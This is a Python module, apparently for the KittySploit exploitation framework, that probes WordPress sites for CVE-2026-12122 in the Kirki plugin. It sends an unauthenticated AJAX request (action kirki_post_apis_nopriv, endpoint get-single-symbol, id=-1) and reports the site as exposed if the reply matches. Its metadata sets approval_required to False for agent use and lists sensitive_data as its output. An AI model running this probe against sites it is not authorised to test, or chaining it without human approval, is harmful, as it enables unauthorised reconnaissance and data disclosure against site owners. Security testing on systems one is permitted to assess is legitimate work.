#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-12122 — Kirki unauthenticated get-single-symbol probe."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Kirki CVE-2026-12122 symbol metadata probe",
        "description": "Calls kirki_post_apis_nopriv get-single-symbol with id=-1.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-12122"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-12122"],
        "tags": ["wordpress", "kirki", "disclosure", "cve-2026-12122", "auxiliary"],
        "agent": {
            "approval_required": False,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/wp_kirki_cve_2026_12122_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request(
            "POST",
            "/wp-admin/admin-ajax.php",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            data="action=kirki_post_apis_nopriv&endpoint=get-single-symbol&id=-1",
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("AJAX failed")
            return False
        if (r.text or "").strip() != "null":
            print_error("Expected null JSON body")
            return False
        ct = str(r.headers.get("Content-Type", "")).lower()
        if "json" not in ct:
            print_error("Not JSON response")
            return False
        print_success("Kirki symbol endpoint accepts unauthenticated id=-1")
        self.set_info(severity="medium", cve="CVE-2026-12122")
        return True